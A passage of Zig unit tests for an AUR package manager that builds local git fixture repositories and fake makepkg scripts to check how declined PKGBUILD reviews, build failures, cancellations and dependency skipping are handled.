            try createAurFixtureRepository(allocator, io, fixture.remote_root, name, if (std.mem.eql(u8, name, "needs-broken-meta")) "broken-meta" else null);
            if (std.mem.eql(u8, name, "needs-broken-meta")) continue;
            const remote = try std.fmt.allocPrint(allocator, "{s}/{s}.git", .{ fixture.remote_root, name });
            defer allocator.free(remote);
            const path = try std.fs.path.join(allocator, &.{ remote, "PKGBUILD" });
            defer allocator.free(path);
            const content = try std.fmt.allocPrint(
                allocator,
                "pkgname={s}\npkgver=1\npkgrel=1\narch=('any')\n{s}",
                .{ name, if (std.mem.eql(u8, name, "broken-meta")) "build() { :; }\n" else "" },
            );
            defer allocator.free(content);
            try writeFixtureFile(io, path, content, false);
            try runFixtureCommand(allocator, io, &.{ "git", "add", "PKGBUILD" }, remote);
            try runFixtureCommand(allocator, io, &.{ "git", "commit", "-m", "metadata fixture" }, remote);
        }
        const makepkg = try std.fs.path.join(allocator, &.{ fixture.root, "makepkg" });
        defer allocator.free(makepkg);
        try writeFixtureFile(io, makepkg,
            \\#!/bin/sh
            \\set -eu
            \\test "${PWD##*/}" = good-meta
            \\printf 'pkgname = good-meta\npkgver = 1-1\npkgdesc = metapackage\nbuilddate = 1700000000\npackager = Shelly Tests\nsize = 0\narch = any\n' > .PKGINFO
            \\tar -czf good-meta-1-1-any.pkg.tar.gz .PKGINFO
            \\rm .PKGINFO
            \\
        , true);
        var manager = try Manager.init(allocator, fixture.environ, .{
            .config_path = fixture.config_path,
            .cache_root = fixture.cache_root,
            .aur_git_base_url = fixture.remote_root,
            .makepkg_command = makepkg,
            .needed = needed,
        });
        defer manager.deinit();
        manager.alpm.disable_transaction_hooks();
        var service = rpc.TestService{ .packages = &.{
            .{ .Name = "broken-meta", .PackageBase = "broken-meta" },
            .{ .Name = "needs-broken-meta", .PackageBase = "needs-broken-meta" },
            .{ .Name = "good-meta", .PackageBase = "good-meta" },
        } };
        service.install(&manager.aur_client);
        var context = operation_api.OperationContext.init(allocator, io);
        defer context.deinit();
        const Capture = struct {
            metadata_failure: bool = false,
            failed: usize = 0,
            built: usize = 0,
            completed: usize = 0,
            completion: ?operation_api.CompletionStatus = null,
            fn answer(_: ?*anyopaque, _: operation_api.Question) operation_api.QuestionResponse {
                return .accepted;
            }
            fn handle(data: ?*anyopaque, event: operation_api.Event) void {
                const self: *@This() = @ptrCast(@alignCast(data.?));
                switch (event) {
                    .failure => |failure| {
                        if (std.mem.indexOf(u8, failure.message, "broken-meta") != null and
                            std.mem.indexOf(u8, failure.message, "MissingPackageFunction") != null)
                            self.metadata_failure = true;
                    },
                    .progress => |progress| {
                        const stage = progress.update.stage orelse return;
                        const name = progress.update.message orelse return;
                        if (std.mem.eql(u8, stage, "aur_package_failed") and
                            (std.mem.eql(u8, name, "broken-meta") or std.mem.eql(u8, name, "needs-broken-meta")))
                            self.failed += 1;
                        if (std.mem.eql(u8, stage, "aur_build_start")) self.built += 1;
                        if (std.mem.eql(u8, stage, "aur_package_completed") and std.mem.eql(u8, name, "good-meta")) self.completed += 1;
                    },
                    .completed => |completion| {
                        if (completion.envelope.parent_id == null and completion.envelope.backend == .aur)
                            self.completion = completion.status;
                    },
                    else => {},
                }
            }
        };
        var capture: Capture = .{};
        context.setQuestionHandler(.{ .function = Capture.answer });
        _ = try context.subscribe(.{ .function = Capture.handle, .data = &capture });
        manager.setOperationContext(&context);
        defer manager.setOperationContext(null);
        try std.testing.expectError(error.BuildFailed, manager.updatePackages(&.{ "broken-meta", "needs-broken-meta", "good-meta" }));
        try std.testing.expect(capture.metadata_failure);
        try std.testing.expectEqual(@as(usize, 2), capture.failed);
        try std.testing.expectEqual(@as(usize, 1), capture.built);
        try std.testing.expectEqual(@as(usize, 1), capture.completed);
        try std.testing.expectEqual(operation_api.CompletionStatus.failed, capture.completion.?);
        var installed_snapshot = (try manager.alpm.get_single_installed_package("good-meta")) orelse return error.TestUnexpectedResult;
        installed_snapshot.deinit(allocator);
        try std.testing.expect((try manager.alpm.get_single_installed_package("broken-meta")) == null);
    }
}

test "AUR upgrades skip declined reviews and continue independent packages" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var temporary = std.testing.tmpDir(.{});
    defer temporary.cleanup();
    const root = try temporary.dir.realPathFileAlloc(io, ".", allocator);
    defer allocator.free(root);
    const remote_root = try std.fs.path.join(allocator, &.{ root, "remotes" });
    defer allocator.free(remote_root);
    const names = [_][]const u8{ "skip-one", "skip-two", "skip-three", "needs-two", "also-needs-two", "skip-suite", "skip-addon", "optional-two" };
    for (names[0..5]) |name| {
        try createAurFixtureRepository(allocator, io, remote_root, name, if (std.mem.endsWith(u8, name, "needs-two")) "skip-two>=1" else null);
    }
    try createSplitAurFixtureRepository(allocator, io, remote_root, "skip-suite", &.{ "skip-suite", "skip-addon" });
    try createAurFixtureRepository(allocator, io, remote_root, "optional-two", null);
    const optional_remote = try std.fs.path.join(allocator, &.{ remote_root, "optional-two.git" });
    defer allocator.free(optional_remote);
    const optional_pkgbuild = try std.fs.path.join(allocator, &.{ optional_remote, "PKGBUILD" });
    defer allocator.free(optional_pkgbuild);
    try writeFixtureFile(io, optional_pkgbuild, "pkgname=optional-two\npkgver=1\npkgrel=1\narch=('any')\noptdepends=('skip-two: optional tool')\npackage() { :; }\n", false);
    try runFixtureCommand(allocator, io, &.{ "git", "add", "PKGBUILD" }, optional_remote);
    try runFixtureCommand(allocator, io, &.{ "git", "commit", "-m", "optional dependency" }, optional_remote);

    const Mode = enum { initial, late, cancel_review, cancel_transaction, cancel_build, install };
    const Case = struct {
        label: []const u8,
        requested: []const []const u8,
        declined: []const []const u8 = &.{"skip-two"},
        installed: []const []const u8 = &.{},
        skipped: []const []const u8 = &.{},
        mode: Mode = .initial,
        seed_two: bool = false,
        seed_old_two: bool = false,
    };
    const cases = [_]Case{
        .{ .label = "first", .requested = &.{ "skip-two", "skip-one", "skip-three" }, .installed = &.{ "skip-one", "skip-three" }, .skipped = &.{"skip-two"} },
        .{ .label = "middle", .requested = &.{ "skip-one", "skip-two", "skip-three" }, .installed = &.{ "skip-one", "skip-three" }, .skipped = &.{"skip-two"} },
        .{ .label = "all", .requested = &.{ "skip-one", "skip-two" }, .declined = &.{ "skip-one", "skip-two" }, .skipped = &.{ "skip-one", "skip-two" } },
        .{ .label = "split", .requested = &.{ "skip-suite", "skip-addon", "skip-suite", "skip-three" }, .declined = &.{"skip-suite"}, .installed = &.{"skip-three"}, .skipped = &.{ "skip-suite", "skip-addon" } },
        .{ .label = "required", .requested = &.{ "skip-two", "needs-two", "also-needs-two", "skip-three" }, .installed = &.{"skip-three"}, .skipped = &.{ "skip-two", "needs-two", "also-needs-two" } },
        .{ .label = "shared", .requested = &.{ "needs-two", "also-needs-two", "skip-three" }, .installed = &.{"skip-three"}, .skipped = &.{ "needs-two", "also-needs-two" } },
        .{ .label = "satisfied", .requested = &.{ "skip-two", "needs-two", "skip-three" }, .installed = &.{ "skip-two", "needs-two", "skip-three" }, .skipped = &.{"skip-two"}, .seed_two = true },
        .{ .label = "too-old", .requested = &.{ "skip-two", "needs-two", "skip-three" }, .installed = &.{ "skip-two", "skip-three" }, .skipped = &.{ "skip-two", "needs-two" }, .seed_two = true, .seed_old_two = true },
        .{ .label = "optional", .requested = &.{ "skip-two", "optional-two", "skip-three" }, .installed = &.{ "optional-two", "skip-three" }, .skipped = &.{"skip-two"} },
        .{ .label = "late", .requested = &.{ "skip-one", "skip-two", "skip-three" }, .installed = &.{ "skip-one", "skip-three" }, .skipped = &.{"skip-two"}, .mode = .late },
        .{ .label = "late-shared", .requested = &.{ "needs-two", "also-needs-two", "skip-three" }, .installed = &.{"skip-three"}, .skipped = &.{ "needs-two", "also-needs-two" }, .mode = .late },
        .{ .label = "cancel-review", .requested = &.{ "skip-two", "skip-three" }, .mode = .cancel_review },
        .{ .label = "cancel-transaction", .requested = &.{ "skip-two", "skip-three" }, .declined = &.{}, .mode = .cancel_transaction },
        .{ .label = "cancel-build", .requested = &.{ "skip-two", "skip-three" }, .mode = .cancel_build },
        .{ .label = "install", .requested = &.{ "skip-two", "skip-three" }, .mode = .install },
    };
    for (cases) |case| {
        errdefer std.debug.print("AUR upgrade skip case: {s}\n", .{case.label});
        var arena = std.heap.ArenaAllocator.init(allocator);
        defer arena.deinit();
        const paths = arena.allocator();
        const case_root = try std.fs.path.join(paths, &.{ root, case.label });
        const cache_root = try std.fs.path.join(paths, &.{ case_root, "cache" });
        const alpm_root = try std.fs.path.join(paths, &.{ case_root, "root" });
        const db_path = try std.fs.path.join(paths, &.{ case_root, "db" });
        const package_cache = try std.fs.path.join(paths, &.{ case_root, "packages" });
        for ([_][]const u8{ cache_root, alpm_root, db_path, package_cache }) |path| try std.Io.Dir.cwd().createDirPath(io, path);
        const marker = try std.fs.path.join(paths, &.{ case_root, "built" });
        const build_version = try std.fs.path.join(paths, &.{ case_root, "version" });
        try writeFixtureFile(io, build_version, if (case.seed_old_two) "0-1" else "1-1", false);
        const makepkg = try std.fs.path.join(paths, &.{ case_root, "makepkg" });
        const script = try std.fmt.allocPrint(paths,
            \\#!/bin/sh
            \\set -eu
            \\name=$(sed -n 's/^pkgname=//p' PKGBUILD)
            \\printf '%s\n' "$name" >> '{s}'
            \\pkgver=$(cat '{s}')
            \\printf 'pkgname = %s\npkgbase = %s\npkgver = %s\npkgdesc = skip fixture\nbuilddate = 1700000000\npackager = Shelly Tests\nsize = 0\narch = any\n' "$name" "$name" "$pkgver" > .PKGINFO
            \\sed -n 's/^[[:space:]]*depends = /depend = /p' .SRCINFO >> .PKGINFO
            \\tar -czf "$name-$pkgver-any.pkg.tar.gz" .PKGINFO
            \\rm -f .PKGINFO
            \\
        , .{ marker, build_version });
        try writeFixtureFile(io, makepkg, script, true);
        const config_path = try std.fs.path.join(paths, &.{ case_root, "pacman.conf" });
        const config = try std.fmt.allocPrint(paths, "[options]\nArchitecture = auto\nSigLevel = Never\nRootDir = {s}\nDBPath = {s}\nCacheDir = {s}\n", .{ alpm_root, db_path, package_cache });
        try writeFixtureFile(io, config_path, config, false);

        var operation_context = operation_api.OperationContext.init(allocator, io);
        defer operation_context.deinit();
        var manager = try Manager.init(allocator, std.testing.environ, .{
            .config_path = config_path,
            .cache_root = cache_root,
            .aur_git_base_url = remote_root,
            .makepkg_command = makepkg,
        });
        defer manager.deinit();
        manager.alpm.disable_transaction_hooks();
        manager.setOperationContext(&operation_context);
        defer manager.setOperationContext(null);
        var published: [names.len]rpc.TestService.Package = undefined;
        for (names, &published) |name, *package| package.* = .{
            .Name = name,
            .PackageBase = if (std.mem.eql(u8, name, "skip-addon")) "skip-suite" else name,
        };
        var service = rpc.TestService{ .packages = &published };
        service.install(&manager.aur_client);
        try manager.bin_variant_cache.put(try allocator.dupe(u8, "skip-two"), null);

        const Capture = struct {
            case: Case,
            manager: *Manager,
            context: *operation_api.OperationContext,
            seeding: bool = false,
            late: bool = false,
            declines: usize = 0,
            transactions: usize = 0,
            skip_count: usize = 0,
            summaries: usize = 0,
            failures: usize = 0,
            completion: ?operation_api.CompletionStatus = null,

            fn answer(data: ?*anyopaque, question: operation_api.Question) operation_api.QuestionResponse {
                const self: *@This() = @ptrCast(@alignCast(data.?));
                if (self.seeding) return .accepted;
                if (question.kind == .select_optional_dependencies) return .accepted;
                if (question.kind == .review_changes) {
                    const name = question.review.?.subject;
                    if (containsConst(self.case.declined, name)) {
                        if (self.case.mode == .cancel_review) self.context.cancel();
                        if ((self.case.mode == .late and !self.late) or self.case.mode == .cancel_build) return .accepted;
                        self.declines += 1;
                        return .declined;
                    }
                    return .accepted;
                }
                if (question.kind == .confirm_transaction) {
                    // Repository/local ALPM transactions have their own confirmations.
                    if (question.envelope.backend != .aur) return .accepted;
                    self.transactions += 1;
                    if (self.case.mode == .cancel_transaction) return .declined;
                    for (question.transaction_plan.?.packages) |package| {
                        if (self.case.mode != .late)
                            std.testing.expect(!containsConst(self.case.skipped, package.name)) catch unreachable;
                    }
                    return .accepted;
                }
                return .default;
            }

            fn info(data: ?*anyopaque, args: events.InformationalArgs) void {
                const self: *@This() = @ptrCast(@alignCast(data.?));
                if (self.seeding) return;
                if (args.event_type == .aur_package_failed) self.failures += 1;
                if (args.event_type == .aur_build_start) {
                    const name = args.package_name orelse return;
                    if (!containsConst(self.case.declined, name)) return;
                    if (self.case.mode == .cancel_build) self.context.cancel();
                    if (self.case.mode == .late and !self.late) {
                        // Force the build boundary to ask for renewed approval,
                        // after planning has already approved this shared base.
                        self.late = true;
                        if (self.manager.approved_pkgbuild_reviews.fetchRemove(name)) |old| {
                            self.manager.allocator.free(old.key);
                            self.manager.allocator.free(old.value.commit);
                        }
                    }
                }
                if (std.mem.startsWith(u8, args.message, "Skipped ")) {
                    if (args.package_name) |name| {
                        self.skip_count += 1;
                        std.testing.expect(containsConst(self.case.skipped, name)) catch unreachable;
                        std.testing.expect(std.mem.indexOf(u8, args.message, "declined") != null) catch unreachable;
                    } else {
                        self.summaries += 1;
                        for (self.case.skipped) |name|
                            std.testing.expect(std.mem.indexOf(u8, args.message, name) != null) catch unreachable;
                    }
                }
            }

            fn event(data: ?*anyopaque, value: operation_api.Event) void {
                const self: *@This() = @ptrCast(@alignCast(data.?));
                if (self.seeding) return;
                switch (value) {
                    .failure => |failure| {
                        if (!failure.recoverable and failure.envelope.backend == .aur and failure.envelope.parent_id == null) {
                            self.failures += 1;
                        }
                    },
                    .completed => |completed| {
                        if (completed.envelope.backend == .aur and completed.envelope.parent_id == null)
                            self.completion = completed.status;
                    },
                    else => {},
                }
            }
        };
        var capture = Capture{ .case = case, .manager = manager, .context = &operation_context };
        operation_context.setQuestionHandler(.{ .function = Capture.answer, .data = &capture });
        const subscription = try operation_context.subscribe(.{ .function = Capture.event, .data = &capture });
        defer _ = operation_context.unsubscribe(subscription);
        _ = try manager.dispatcher.addInformationalHandler(.{ .function = Capture.info, .data = &capture });
        if (case.seed_two) {
            capture.seeding = true;
            try manager.installPackages(&.{"skip-two"});
            const approved = manager.approved_pkgbuild_reviews.fetchRemove("skip-two").?;
            allocator.free(approved.key);
            allocator.free(approved.value.commit);
            try std.Io.Dir.cwd().deleteFile(io, marker);
            try writeFixtureFile(io, build_version, "1-1", false);
            capture.seeding = false;
        }

        switch (case.mode) {
            .initial, .late => {
                try manager.updatePackages(case.requested);
                try std.testing.expectEqual(operation_api.CompletionStatus.success, capture.completion.?);
                try std.testing.expectEqual(@as(usize, 0), capture.failures);
                try std.testing.expectEqual(case.declined.len, capture.declines);
                try std.testing.expectEqual(@as(usize, if (case.installed.len == 0) 0 else 1), capture.transactions);
            },
            .cancel_review, .cancel_transaction, .cancel_build => {
                try std.testing.expectError(error.Cancelled, manager.updatePackages(case.requested));
                try std.testing.expectEqual(operation_api.CompletionStatus.cancelled, capture.completion.?);
            },
            .install => try std.testing.expectError(error.PkgbuildReviewDeclined, manager.installPackages(case.requested)),
        }
        try std.testing.expect(manager.upgrade_reviews == null);
        try std.testing.expectEqual(case.skipped.len, capture.skip_count);
        try std.testing.expectEqual(@as(usize, if (case.skipped.len == 0) 0 else 1), capture.summaries);
        for (names) |name| {
            const name_z = try paths.dupeSentinel(u8, name, 0);
            try std.testing.expectEqual(containsConst(case.installed, name), manager.alpm.is_package_installed(name_z));
        }
        const built = std.Io.Dir.cwd().readFileAlloc(io, marker, paths, .limited(4096)) catch |err| switch (err) {
            error.FileNotFound => "",
            else => return err,
        };
        for (case.declined) |name| try std.testing.expect(std.mem.indexOf(u8, built, name) == null);
        if (std.mem.eql(u8, case.label, "all")) {
            // A decline is scoped to this run; the same manager can retry later.
            capture.seeding = true;
            try manager.updatePackages(case.requested);
            try std.testing.expect(manager.alpm.is_package_installed("skip-one"));
            try std.testing.expect(manager.alpm.is_package_installed("skip-two"));
        }
    }
}

test "AUR package failures are emitted after all builds and fail the operation" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var temporary = std.testing.tmpDir(.{});
    defer temporary.cleanup();
    const root = try temporary.dir.realPathFileAlloc(io, ".", allocator);
    defer allocator.free(root);

    const remote_root = try std.fs.path.join(allocator, &.{ root, "remotes" });
    defer allocator.free(remote_root);
    const cache_root = try std.fs.path.join(allocator, &.{ root, "cache" });
    defer allocator.free(cache_root);
    const alpm_root = try std.fs.path.join(allocator, &.{ root, "alpm-root" });
    defer allocator.free(alpm_root);
    const db_path = try std.fs.path.join(allocator, &.{ root, "db" });
    defer allocator.free(db_path);
    const package_cache = try std.fs.path.join(allocator, &.{ root, "packages" });
    defer allocator.free(package_cache);
    try std.Io.Dir.cwd().createDirPath(io, remote_root);
    try std.Io.Dir.cwd().createDirPath(io, cache_root);
    try std.Io.Dir.cwd().createDirPath(io, alpm_root);
    try std.Io.Dir.cwd().createDirPath(io, db_path);
    try std.Io.Dir.cwd().createDirPath(io, package_cache);
    try createAurFixtureRepository(allocator, io, remote_root, "failure-one", null);
    try createAurFixtureRepository(allocator, io, remote_root, "failure-two", null);

    const fake_makepkg_path = try std.fs.path.join(allocator, &.{ root, "fake-makepkg" });
    defer allocator.free(fake_makepkg_path);
    try writeFixtureFile(io, fake_makepkg_path, "#!/bin/sh\nexit 1\n", true);

    const config_path = try std.fs.path.join(allocator, &.{ root, "pacman.conf" });
    defer allocator.free(config_path);
    const config = try std.fmt.allocPrint(
        allocator,
        "[options]\nArchitecture = auto\nSigLevel = Never\nRootDir = {s}\nDBPath = {s}\nCacheDir = {s}\n",
        .{ alpm_root, db_path, package_cache },
    );
    defer allocator.free(config);
    try writeFixtureFile(io, config_path, config, false);

    var operation_context = operation_api.OperationContext.init(allocator, io);
    defer operation_context.deinit();
    operation_context.setQuestionHandler(.{
        .function = struct {
            fn answer(_: ?*anyopaque, question: operation_api.Question) operation_api.QuestionResponse {
                return switch (question.kind) {
                    .review_changes, .confirm_transaction => .accepted,
                    else => .default,
                };
            }
        }.answer,
    });

    const Capture = struct {
        expected_kind: operation_api.OperationKind = .install,
        build_starts: usize = 0,
        failure_statuses: usize = 0,
        failure_progress: usize = 0,
        failure_one: usize = 0,
        failure_two: usize = 0,
        emitted_before_all_builds: bool = false,
        completion_before_failures: bool = false,
        completion: ?operation_api.CompletionStatus = null,

        fn reset(self: *@This(), kind: operation_api.OperationKind) void {
            self.* = .{ .expected_kind = kind };
        }

        fn handle(data: ?*anyopaque, event: operation_api.Event) void {
            const self: *@This() = @ptrCast(@alignCast(data.?));
            const envelope = switch (event) {
                inline else => |payload| payload.envelope,
            };
            if (envelope.backend != .aur or
                envelope.kind != self.expected_kind or
                envelope.parent_id != null) return;

            switch (event) {
                .status => |status| {
                    const code = status.code orelse return;
                    if (std.mem.eql(u8, code, "aur_build_start")) {
                        self.build_starts += 1;
                    } else if (std.mem.eql(u8, code, "aur_package_failed")) {
                        self.failure_statuses += 1;
                        if (self.build_starts != 2) self.emitted_before_all_builds = true;
                        std.debug.assert(std.mem.eql(u8, status.message, "Could not build the requested package. See the build details for the failed stage and command output."));
                    }
                },
                .progress => |progress| {
                    const stage = progress.update.stage orelse return;
                    if (!std.mem.eql(u8, stage, "aur_package_failed")) return;
                    self.failure_progress += 1;
                    if (self.build_starts != 2) self.emitted_before_all_builds = true;
                    const name = progress.update.message orelse return;
                    if (std.mem.eql(u8, name, "failure-one")) self.failure_one += 1;
                    if (std.mem.eql(u8, name, "failure-two")) self.failure_two += 1;
                },
                .completed => |completed| {
                    self.completion = completed.status;
                    self.completion_before_failures = self.failure_statuses != 2 or self.failure_progress != 2;
                },
                else => {},
            }
        }
    };
    var capture: Capture = .{};
    const subscription = try operation_context.subscribe(.{
        .function = Capture.handle,
        .data = &capture,
    });
    defer _ = operation_context.unsubscribe(subscription);

    var manager = try Manager.init(allocator, std.testing.environ, .{
        .config_path = config_path,
        .cache_root = cache_root,
        .aur_git_base_url = remote_root,
        .makepkg_command = fake_makepkg_path,
    });
    defer manager.deinit();
    manager.setOperationContext(&operation_context);
    defer manager.setOperationContext(null);
    var service = rpc.TestService{ .packages = &.{
        .{ .Name = "failure-one", .PackageBase = "failure-one" },
        .{ .Name = "failure-two", .PackageBase = "failure-two" },
    } };
    service.install(&manager.aur_client);

    const package_names = &.{ "failure-one", "failure-two" };
    try std.testing.expectError(error.BuildFailed, manager.installPackages(package_names));
    try std.testing.expectEqual(@as(usize, 2), capture.build_starts);
    try std.testing.expectEqual(@as(usize, 2), capture.failure_statuses);
    try std.testing.expectEqual(@as(usize, 2), capture.failure_progress);
    try std.testing.expectEqual(@as(usize, 1), capture.failure_one);
    try std.testing.expectEqual(@as(usize, 1), capture.failure_two);
    try std.testing.expect(!capture.emitted_before_all_builds);
    try std.testing.expect(!capture.completion_before_failures);
    try std.testing.expectEqual(operation_api.CompletionStatus.failed, capture.completion.?);

    capture.reset(.update);
    try std.testing.expectError(error.BuildFailed, manager.updatePackages(package_names));
    try std.testing.expectEqual(@as(usize, 2), capture.build_starts);
    try std.testing.expectEqual(@as(usize, 2), capture.failure_statuses);
    try std.testing.expectEqual(@as(usize, 2), capture.failure_progress);
    try std.testing.expectEqual(@as(usize, 1), capture.failure_one);
    try std.testing.expectEqual(@as(usize, 1), capture.failure_two);
    try std.testing.expect(!capture.emitted_before_all_builds);
    try std.testing.expect(!capture.completion_before_failures);
    try std.testing.expectEqual(operation_api.CompletionStatus.failed, capture.completion.?);
}

test "AUR package preparation failure does not stop valid packages" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var temporary = std.testing.tmpDir(.{});
    defer temporary.cleanup();
    const root = try temporary.dir.realPathFileAlloc(io, ".", allocator);
    defer allocator.free(root);

    const remote_root = try std.fs.path.join(allocator, &.{ root, "remotes" });
    defer allocator.free(remote_root);
    const cache_root = try std.fs.path.join(allocator, &.{ root, "cache" });
    defer allocator.free(cache_root);
    const alpm_root = try std.fs.path.join(allocator, &.{ root, "alpm-root" });
    defer allocator.free(alpm_root);
    const db_path = try std.fs.path.join(allocator, &.{ root, "db" });
    defer allocator.free(db_path);
    const package_cache = try std.fs.path.join(allocator, &.{ root, "packages" });
    defer allocator.free(package_cache);
    try std.Io.Dir.cwd().createDirPath(io, remote_root);
    try std.Io.Dir.cwd().createDirPath(io, cache_root);
    try std.Io.Dir.cwd().createDirPath(io, alpm_root);
    try std.Io.Dir.cwd().createDirPath(io, db_path);
    try std.Io.Dir.cwd().createDirPath(io, package_cache);
    try createAurFixtureRepository(allocator, io, remote_root, "valid-after-invalid", null);

    const invalid_remote = try std.fs.path.join(allocator, &.{ remote_root, "invalid-metadata.git" });
    defer allocator.free(invalid_remote);
    try std.Io.Dir.cwd().createDirPath(io, invalid_remote);
    const invalid_pkgbuild = try std.fs.path.join(allocator, &.{ invalid_remote, "PKGBUILD" });
    defer allocator.free(invalid_pkgbuild);
    try writeFixtureFile(io, invalid_pkgbuild,
        \\pkgname=invalid-metadata
        \\pkgver=1
        \\pkgrel=1
        \\arch=('any')
        \\install="$missing.install"
        \\package() { :; }
    , false);
    const invalid_srcinfo = try std.fs.path.join(allocator, &.{ invalid_remote, ".SRCINFO" });
    defer allocator.free(invalid_srcinfo);
    try writeFixtureFile(
        io,
        invalid_srcinfo,
        "pkgbase = invalid-metadata\n\tpkgver = 1\n\tpkgrel = 1\n\tarch = any\npkgname = invalid-metadata\n",
        false,
    );
    try runFixtureCommand(allocator, io, &.{ "git", "init" }, invalid_remote);
    try runFixtureCommand(allocator, io, &.{ "git", "config", "user.email", "shelly-tests@example.invalid" }, invalid_remote);
    try runFixtureCommand(allocator, io, &.{ "git", "config", "user.name", "Shelly Tests" }, invalid_remote);
    try runFixtureCommand(allocator, io, &.{ "git", "add", "PKGBUILD", ".SRCINFO" }, invalid_remote);
    try runFixtureCommand(allocator, io, &.{ "git", "commit", "-m", "fixture" }, invalid_remote);

    const fake_makepkg_path = try std.fs.path.join(allocator, &.{ root, "fake-makepkg" });
    defer allocator.free(fake_makepkg_path);
    try writeFixtureFile(io, fake_makepkg_path,
        \\#!/bin/sh
        \\if grep -q '^pkgname=valid-after-invalid$' PKGBUILD; then
        \\  printf 'pkgname = valid-after-invalid\npkgbase = valid-after-invalid\npkgver = 1-1\npkgdesc = valid fixture\nurl = https://example.invalid\nbuilddate = 1700000000\npackager = Shelly Tests\nsize = 0\narch = any\n' > .PKGINFO
        \\  tar -czf valid-after-invalid-1-1-any.pkg.tar.gz .PKGINFO
        \\  rm -f .PKGINFO
        \\  exit 0
        \\fi
        \\exit 1
    , true);

    const config_path = try std.fs.path.join(allocator, &.{ root, "pacman.conf" });
    defer allocator.free(config_path);
    const config = try std.fmt.allocPrint(
        allocator,
        "[options]\nArchitecture = auto\nSigLevel = Never\nRootDir = {s}\nDBPath = {s}\nCacheDir = {s}\n",
        .{ alpm_root, db_path, package_cache },
    );
    defer allocator.free(config);
    try writeFixtureFile(io, config_path, config, false);

    var operation_context = operation_api.OperationContext.init(allocator, io);
    defer operation_context.deinit();
    operation_context.setQuestionHandler(.{
        .function = struct {
            fn answer(_: ?*anyopaque, question: operation_api.Question) operation_api.QuestionResponse {
                return switch (question.kind) {
                    .review_changes, .confirm_transaction => .accepted,
                    else => .default,
                };
            }
        }.answer,
    });

    const Capture = struct {
        valid_completed: usize = 0,
        invalid_failed: usize = 0,
        completion: ?operation_api.CompletionStatus = null,

        fn handle(data: ?*anyopaque, event: operation_api.Event) void {
            const self: *@This() = @ptrCast(@alignCast(data.?));
            const envelope = switch (event) {
                inline else => |payload| payload.envelope,
            };
            if (envelope.backend != .aur or envelope.kind != .install or envelope.parent_id != null) return;

            switch (event) {
                .progress => |progress| {
                    const stage = progress.update.stage orelse return;
                    const name = progress.update.message orelse return;
                    if (std.mem.eql(u8, stage, "aur_package_completed") and
                        std.mem.eql(u8, name, "valid-after-invalid"))
                    {
                        self.valid_completed += 1;
                    } else if (std.mem.eql(u8, stage, "aur_package_failed") and
                        std.mem.eql(u8, name, "invalid-metadata"))
                    {
                        self.invalid_failed += 1;
                    }
                },
                .completed => |completed| self.completion = completed.status,
                else => {},
            }
        }
    };
    var capture: Capture = .{};
    const subscription = try operation_context.subscribe(.{
        .function = Capture.handle,
        .data = &capture,
    });
    defer _ = operation_context.unsubscribe(subscription);

    var manager = try Manager.init(allocator, std.testing.environ, .{
        .config_path = config_path,
        .cache_root = cache_root,
        .aur_git_base_url = remote_root,
        .makepkg_command = fake_makepkg_path,
    });
    defer manager.deinit();
    manager.alpm.disable_transaction_hooks();
    manager.setOperationContext(&operation_context);
    defer manager.setOperationContext(null);
    _ = try manager.cachePkgbase("invalid-metadata", "invalid-metadata");
    _ = try manager.cachePkgbase("valid-after-invalid", "valid-after-invalid");

    try std.testing.expectError(
        error.BuildFailed,
        manager.installPackages(&.{ "invalid-metadata", "valid-after-invalid" }),
    );
    try std.testing.expectEqual(@as(usize, 1), capture.invalid_failed);
    try std.testing.expectEqual(@as(usize, 1), capture.valid_completed);
    try std.testing.expectEqual(operation_api.CompletionStatus.failed, capture.completion.?);

    const valid_name = try allocator.dupeSentinel(u8, "valid-after-invalid", 0);
    defer allocator.free(valid_name);
    try std.testing.expect(manager.alpm.is_package_installed(valid_name));
}

test "build-only dependencies are removed after a failed build" {
    const allocator = std.testing.allocator;
    const io = std.testing.io;
    var temporary = std.testing.tmpDir(.{});
    defer temporary.cleanup();
    const root = try temporary.dir.realPathFileAlloc(io, ".", allocator);
    defer allocator.free(root);

    const remote_root = try std.fs.path.join(allocator, &.{ root, "remotes" });
    defer allocator.free(remote_root);
    const cache_root = try std.fs.path.join(allocator, &.{ root, "cache" });
    defer allocator.free(cache_root);
    const alpm_root = try std.fs.path.join(allocator, &.{ root, "alpm-root" });
    defer allocator.free(alpm_root);
    const db_path = try std.fs.path.join(allocator, &.{ root, "db" });
    defer allocator.free(db_path);
    const package_cache = try std.fs.path.join(allocator, &.{ root, "packages" });
    defer allocator.free(package_cache);
    try std.Io.Dir.cwd().createDirPath(io, remote_root);
    try std.Io.Dir.cwd().createDirPath(io, cache_root);
    try std.Io.Dir.cwd().createDirPath(io, alpm_root);
    try std.Io.Dir.cwd().createDirPath(io, db_path);
    try std.Io.Dir.cwd().createDirPath(io, package_cache);

    // The build-only dependency is a real AUR fixture that the fake makepkg
    // below builds into an installable package archive.
    try createAurFixtureRepository(allocator, io, remote_root, "makedep-tool", null);

    // The requested package needs the tool only for its build, and its own
    // build fails.
    const failpkg_remote = try std.fs.path.join(allocator, &.{ remote_root, "failpkg.git" });
    defer allocator.free(failpkg_remote);
    try std.Io.Dir.cwd().createDirPath(io, failpkg_remote);
    const failpkg_pkgbuild = try std.fs.path.join(allocator, &.{ failpkg_remote, "PKGBUILD" });
    defer allocator.free(failpkg_pkgbuild);
    try writeFixtureFile(io, failpkg_pkgbuild,
        \\pkgname=failpkg
        \\pkgver=1
        \\pkgrel=1
        \\arch=('any')
        \\makedepends=('makedep-tool')
        \\package() { :; }
    , false);
    const failpkg_srcinfo = try std.fs.path.join(allocator, &.{ failpkg_remote, ".SRCINFO" });
    defer allocator.free(failpkg_srcinfo);
    try writeFixtureFile(io, failpkg_srcinfo, "pkgbase = failpkg\n\tpkgver = 1\n\tpkgrel = 1\n\tarch = any\n\tmakedepends = makedep-tool\n\tpkgname = failpkg\n", false);
    try runFixtureCommand(allocator, io, &.{ "git", "init" }, failpkg_remote);
    try runFixtureCommand(allocator, io, &.{ "git", "config", "user.email", "shelly-tests@example.invalid" }, failpkg_remote);
    try runFixtureCommand(allocator, io, &.{ "git", "config", "user.name", "Shelly Tests" }, failpkg_remote);
    try runFixtureCommand(allocator, io, &.{ "git", "add", "PKGBUILD", ".SRCINFO" }, failpkg_remote);
    try runFixtureCommand(allocator, io, &.{ "git", "commit", "-m", "fixture" }, failpkg_remote);

    // The fake makepkg produces a valid package archive for the dependency
    // and fails for everything else.
